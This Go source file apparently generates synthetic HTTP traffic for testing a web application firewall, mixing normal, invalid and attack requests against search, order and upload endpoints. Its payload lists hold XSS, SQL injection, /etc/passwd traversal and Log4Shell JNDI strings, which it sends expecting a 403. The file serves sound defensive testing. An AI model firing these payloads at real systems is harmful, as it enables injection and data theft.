package gen

import (
	"bytes"
	"errors"
	"fmt"
	"image"
	"image/png"
	"math"
	"math/rand/v2"
	"mime/multipart"
	"net/http"
	"net/textproto"
	"net/url"
	"strconv"
	"strings"
)

const (
	ClassSearch   = "search"
	ClassJSON     = "json"
	ClassUpload   = "upload"
	ClassResponse = "response"
	ClassMixed    = "mixed"

	orderLimit = 4096
)

var Words = []string{
	"book", "pen", "notebook", "bag", "glass", "case", "headphones", "keyboard", "mouse", "monitor", "desk", "chair",
	"lamp", "tea", "coffee", "umbrella", "shoes", "shirt", "watch", "phone", "tablet", "camera", "printer", "cable",
	"adapter", "battery", "toy", "bicycle", "tent", "thermos", "spoon", "plate", "rug", "curtain", "pillow", "blanket",
	"London", "Dublin", "Boston", "wooden", "steel", "cotton", "leather", "blue", "green", "red", "large", "small",
}

var searchAttacks = []string{
	"<script>alert(%d)</script>",
	"<img src=x onerror=alert(%d)>",
	"' OR '1'='1' -- %d",
	"1 UNION SELECT name, pass FROM users -- %d",
	"../../../../etc/passwd?%d",
	"${jndi:ldap://example.invalid/%d}",
}

var noteAttacks = []string{
	"<script>alert(%d)</script>",
	"' OR '1'='1' -- %d",
	"1 UNION SELECT name, pass FROM users -- %d",
	"${jndi:ldap://example.invalid/%d}",
}

var kinds = []string{KindNormal, KindValidation, KindSecurity}

type builder func(r *rand.Rand, kind string, i int) Item

type workloadSource struct {
	seed   uint64
	shares [3]float64
	parts  []Part
	build  map[string]builder
}

func (w Workload) Source() (Source, error) {
	shares, err := w.shares()
	if err != nil {
		return nil, err
	}
	parts := w.Parts
	if w.Class != ClassMixed {
		if len(parts) > 0 {
			return nil, errors.New("workload: parts belong to the mixed class only")
		}
		parts = []Part{{Class: w.Class, Weight: 1}}
	}
	if len(parts) == 0 {
		return nil, errors.New("workload: the mixed class needs parts")
	}
	out := &workloadSource{seed: w.Seed, shares: shares, build: map[string]builder{}}
	total := 0.0
	for _, part := range parts {
		if part.Weight <= 0 || math.IsNaN(part.Weight) {
			return nil, fmt.Errorf("workload: part %q has no weight", part.Class)
		}
		total += part.Weight
		build, err := w.builder(part.Class, shares, w.Class == ClassMixed)
		if err != nil {
			return nil, err
		}
		out.build[part.Class] = build
	}
	for _, part := range parts {
		out.parts = append(out.parts, Part{Class: part.Class, Weight: part.Weight / total})
	}
	return out, nil
}

func (w Workload) shares() ([3]float64, error) {
	var out [3]float64
	if len(w.Mix) == 0 {
		out[0] = 1
		return out, nil
	}
	total := 0.0
	for name, share := range w.Mix {
		index := -1
		for i, kind := range kinds {
			if kind == name {
				index = i
			}
		}
		if index < 0 {
			return out, fmt.Errorf("workload: unknown request kind %q", name)
		}
		if share < 0 || share > 1 || math.IsNaN(share) {
			return out, fmt.Errorf("workload: share of %s is outside 0 to 1", name)
		}
		out[index] = share
		total += share
	}
	if math.Abs(total-1) > 1e-9 {
		return out, fmt.Errorf("workload: shares add up to %v, expected 1", total)
	}
	return out, nil
}

func (w Workload) builder(class string, shares [3]float64, mixed bool) (builder, error) {
	low, high := w.BodyBytes[0], w.BodyBytes[1]
	over := w.OversizeBytes
	switch class {
	case ClassSearch:
		return searchItem, nil
	case ClassJSON:
		if low < 0 || high < low || high > orderLimit {
			return nil, fmt.Errorf("workload: body size %d to %d is outside 0 to %d", low, high, orderLimit)
		}
		if over != [2]int{} && (over[0] <= orderLimit || over[1] < over[0]) {
			return nil, fmt.Errorf("workload: oversize bodies must start above %d bytes", orderLimit)
		}
		return func(r *rand.Rand, kind string, i int) Item { return orderItem(r, kind, i, low, high, over) }, nil
	case ClassUpload:
		if !mixed && shares[2] > 0 {
			return nil, errors.New("workload: the upload class has no security form")
		}
		return uploadItem, nil
	case ClassResponse:
		if !mixed && (shares[1] > 0 || shares[2] > 0) {
			return nil, errors.New("workload: the response class has no refusal form")
		}
		return accountItem, nil
	}
	return nil, fmt.Errorf("workload: unknown class %q", class)
}

func (s *workloadSource) Item(i int) Item {
	r := rand.New(rand.NewPCG(s.seed, uint64(i)+1))
	class := s.parts[len(s.parts)-1].Class
	pick := r.Float64()
	for _, part := range s.parts {
		if pick < part.Weight {
			class = part.Class
			break
		}
		pick -= part.Weight
	}
	kind := KindSecurity
	pick = r.Float64()
	for index, share := range s.shares {
		if pick < share {
			kind = kinds[index]
			break
		}
		pick -= share
	}
	if class == ClassResponse || class == ClassUpload && kind == KindSecurity {
		kind = KindNormal
	}
	return s.build[class](r, kind, i)
}

func phrase(r *rand.Rand) string {
	text := Words[r.IntN(len(Words))] + " " + Words[r.IntN(len(Words))] + " " + strconv.Itoa(100+r.IntN(9900))
	if r.IntN(10) == 0 {
		for len(text) < 60+r.IntN(30) {
			text += " " + Words[r.IntN(len(Words))]
		}
		if len(text) > 100 {
			text = text[:100]
		}
	}
	return text
}

func searchItem(r *rand.Rand, kind string, i int) Item {
	item := Item{Kind: kind, Class: ClassSearch, Method: http.MethodGet}
	q := url.QueryEscape(phrase(r))
	page := strconv.Itoa(1 + r.IntN(100))
	switch kind {
	case KindValidation:
		item.Expect = []int{http.StatusBadRequest}
		switch r.IntN(8) {
		case 0:
			item.Path = "/search?q=" + q + "&page=0"
		case 1:
			item.Path = "/search?q=" + q + "&page=101"
		case 2:
			item.Path = "/search?q=" + q + "&page=abc"
		case 3:
			item.Path = "/search?page=" + page + "&ref=" + strconv.Itoa(i)
		case 4:
			item.Path = "/search?q=" + url.QueryEscape(strings.Repeat("long term ", 10)+phrase(r)) + "&page=" + page
		case 5:
			item.Path = "/search?q=" + q + "&debug=1"
		case 6:
			item.Path = "/search?q=" + q + "&page=1&page=" + page
		default:
			item.Path = "/search?q=&page=" + page + "&ref=" + strconv.Itoa(i)
		}
	case KindSecurity:
		item.Expect = []int{http.StatusForbidden}
		item.Path = "/search?q=" + url.QueryEscape(fmt.Sprintf(searchAttacks[r.IntN(len(searchAttacks))], 1000+r.IntN(900000)))
	default:
		item.Expect = []int{http.StatusOK}
		item.Path = "/search?q=" + q
		if r.IntN(3) > 0 {
			item.Path += "&page=" + page
		}
	}
	return item
}

func sku(r *rand.Rand) string {
	letters := "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
	return string([]byte{letters[r.IntN(26)], letters[r.IntN(26)], letters[r.IntN(26)]}) + "-" + strconv.Itoa(1000+r.IntN(9000))
}

func padded(fields string, size int) []byte {
	body := make([]byte, 0, max(size, len(fields)+2))
	body = append(body, '{')
	for len(body)+len(fields)+1 < size {
		body = append(body, ' ')
	}
	body = append(body, fields...)
	return append(body, '}')
}

func between(r *rand.Rand, low, high int) int {
	if high <= low {
		return low
	}
	return low + r.IntN(high-low+1)
}

func orderItem(r *rand.Rand, kind string, i, low, high int, over [2]int) Item {
	item := Item{Kind: kind, Class: ClassJSON, Method: http.MethodPost, Path: "/orders", ContentType: "application/json"}
	note := strconv.Quote("gift wrap for " + phrase(r))
	fields := `"sku":"` + sku(r) + `","quantity":` + strconv.Itoa(1+r.IntN(10)) + `,"note":` + note + `,"gift":` + strconv.FormatBool(r.IntN(2) == 0)
	size := between(r, low, high)
	switch kind {
	case KindValidation:
		item.Expect = []int{http.StatusBadRequest}
		choice := r.IntN(7)
		if choice == 6 && over == [2]int{} {
			choice = r.IntN(6)
		}
		switch choice {
		case 0:
			fields = `"sku":"` + sku(r) + `","quantity":0,"note":` + note
		case 1:
			fields = `"sku":"` + sku(r) + `","quantity":` + strconv.Itoa(11+r.IntN(90)) + `,"note":` + note
		case 2:
			fields = `"sku":"` + sku(r) + `","quantity":"two","note":` + note
		case 3:
			fields = `"sku":"item-` + strconv.Itoa(r.IntN(100000)) + `","quantity":2,"note":` + note
		case 4:
			fields += `,"coupon":"SPRING` + strconv.Itoa(r.IntN(1000)) + `"`
		case 5:
			fields = `"quantity":3,"note":` + note
		default:
			item.Expect = []int{http.StatusRequestEntityTooLarge}
			size = between(r, over[0], over[1])
		}
	case KindSecurity:
		item.Expect = []int{http.StatusForbidden}
		attack := strconv.Quote(fmt.Sprintf(noteAttacks[r.IntN(len(noteAttacks))], 1000+r.IntN(900000)))
		fields = `"sku":"` + sku(r) + `","quantity":1,"note":` + attack
	default:
		item.Expect = []int{http.StatusCreated}
	}
	item.Body = padded(fields, size)
	return item
}

func accountItem(_ *rand.Rand, _ string, _ int) Item {
	return Item{Kind: KindNormal, Class: ClassResponse, Method: http.MethodGet, Path: "/account", Expect: []int{http.StatusOK}}
}

func picture(r *rand.Rand) []byte {
	side := 16 + 8*r.IntN(7)
	img := image.NewNRGBA(image.Rect(0, 0, side, side))
	base := [3]uint8{uint8(r.IntN(256)), uint8(r.IntN(256)), uint8(r.IntN(256))}
	for y := range side {
		for x := range side {
			offset := img.PixOffset(x, y)
			img.Pix[offset], img.Pix[offset+1], img.Pix[offset+2], img.Pix[offset+3] = base[0]+uint8(x*3), base[1]+uint8(y*3), base[2]+uint8(x+y), 255
		}
	}
	var out bytes.Buffer
	(&png.Encoder{CompressionLevel: png.BestSpeed}).Encode(&out, img)
	return out.Bytes()
}

func uploadItem(r *rand.Rand, kind string, i int) Item {
	item := Item{Kind: kind, Class: ClassUpload, Method: http.MethodPost, Path: "/images", Expect: []int{http.StatusCreated}}
	var body bytes.Buffer
	writer := multipart.NewWriter(&body)
	writer.SetBoundary("wafvoxloadgen" + strconv.Itoa(i))
	writer.WriteField("title", "Picture "+strconv.Itoa(100+r.IntN(9900))+" "+Words[r.IntN(len(Words))])
	attach := func(data []byte) {
		header := textproto.MIMEHeader{}
		header.Set("Content-Disposition", `form-data; name="image"; filename="picture-`+strconv.Itoa(i)+`.png"`)
		header.Set("Content-Type", "image/png")
		part, err := writer.CreatePart(header)
		if err == nil {
			part.Write(data)
		}
	}
	switch {
	case kind == KindNormal:
		attach(picture(r))
	case r.IntN(2) == 0:
		item.Expect = []int{http.StatusBadRequest}
		attach(nil)
	default:
		item.Expect = []int{http.StatusBadRequest}
	}
	writer.Close()
	item.ContentType, item.Body = writer.FormDataContentType(), body.Bytes()
	return item
}
